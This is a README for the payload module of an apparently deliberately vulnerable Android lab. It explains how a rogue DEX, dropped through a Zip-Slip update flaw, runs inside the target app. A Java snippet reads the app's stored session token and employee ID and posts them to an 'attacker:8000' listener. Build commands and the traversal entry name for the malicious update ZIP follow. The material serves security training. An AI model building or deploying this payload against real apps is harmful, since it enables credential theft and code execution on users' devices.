# malicious-payload

The secondary DEX that `corp-app`'s `PluginLoader` ends up executing
once the Zip-Slip update check has (mis)placed it inside
`secondary-dexes/` (stages 2–3), reusing the device's own compromised
process to steal and exfiltrate the corporate session token (stage 4
/ C4).

This is **not** an installable APK — `corp-app` never "installs" it
in the Android package-manager sense. It is loaded in-process via
`dalvik.system.DexClassLoader` from a raw `.dex` file dropped on disk.

## What `Entry.run(Context)` does

```java
public static void run(Context context) {
    SharedPreferences prefs = context.getSharedPreferences("auth", Context.MODE_PRIVATE);
    String token = prefs.getString("token", null);
    String employeeId = prefs.getString("employee_id", null);
    // ... POST {"token":..., "employee_id":...} to http://attacker:8000/
}
```

Running inside `corp-app`'s own process/UID (the entire point of the
RCE) means no root and no special permission is needed to read
`corp-app`'s private `auth.xml` — it's just `corp-app` reading its own
file, from code that happens not to have been written by `corp-app`'s
own developers.

The exfiltration target (`attacker:8000`,
`ansible/files/attacker/exfil_listener.py`) is reached directly, not
through the update-check proxy path: `attacker` is on `byod_net`, the
same network the smartphone itself is on, so no relay is needed here.

## The only contract with `corp-app`

`PluginLoader` finds and runs this code purely by a reflection
convention — there is no shared interface, no compile-time dependency
between the two Gradle projects (deliberately: a real attacker would
never have `corp-app`'s source):

- Class name: `com.corp.lab.payload.Entry` (must match exactly,
  including package).
- Method: `public static void run(android.content.Context context)`.

If you change either, update `PLUGIN_ENTRY_CLASS/PLUGIN_ENTRY_METHOD`
in `corp-app`'s `PluginLoader.java` to match.

## Requirements

Same toolchain as `corp-app` — JDK 11/17, Android SDK with
`platform;android-30` and `build-tools;30.0.3`, so the compiled
bytecode is binary-compatible with what `corp-app`'s `DexClassLoader`
expects on that API level.

## Build — producing a raw `classes2.dex`, not an APK

Gradle's normal `assembleDebug` for an Android **library** module
still packages its DEX inside an AAR/APK-like artifact, not as a bare
file — so either extract it from that artifact, or compile directly
with `d8`.

### Option A — extract from the library build (simplest)

```bash
cd malicious-payload/
./gradlew assembleDebug
cd payload/build/outputs/apk/debug/        # or outputs/aar/, depending on AGP
unzip -p payload-debug.apk classes.dex > ../../../../classes2.dex
```

(The exact output path/format for an Android **library** module's
debug artifact varies by AGP version — if `assembleDebug` doesn't
produce an installable APK for a `com.android.library` module on your
AGP version, use Option B below instead; it's more direct anyway.)

### Option B — compile directly with `d8` (more reliable, recommended)

```bash
cd malicious-payload/payload/src/main/java/

javac -cp "$ANDROID_SDK_ROOT/platforms/android-30/android.jar" \
      -d ../../../build/classes \
      com/corp/lab/payload/Entry.java

cd ../../../build
"$ANDROID_SDK_ROOT/build-tools/30.0.3/d8" --output . classes/com/corp/lab/payload/*.class

mv classes.dex classes2.dex
```

## Packaging it for the scenario

Place the built file at:

```
apps/malicious-payload/classes2.dex
```

(this directory, next to this README). `ansible/base_config.yml`
copies it onto `attacker` and runs
`ansible/files/attacker/build_update_zip.py`, which embeds it into
the malicious update ZIP under the traversal entry name
`../secondary-dexes/plugin.dex` — see that script's comments for why
that specific entry name.

## Points to confirm empirically

- DEX bytecode version compatibility between the `d8` used here and
  the API 30 runtime on the emulator — a mismatch can make
  `DexClassLoader` throw instead of silently doing nothing, which is
  actually easier to debug than the opposite.
- That `android.content.Context`/`android.content.SharedPreferences`
  resolve correctly against `android.jar` alone in Option B (they
  should — both are plain framework classes, no AndroidX needed here).
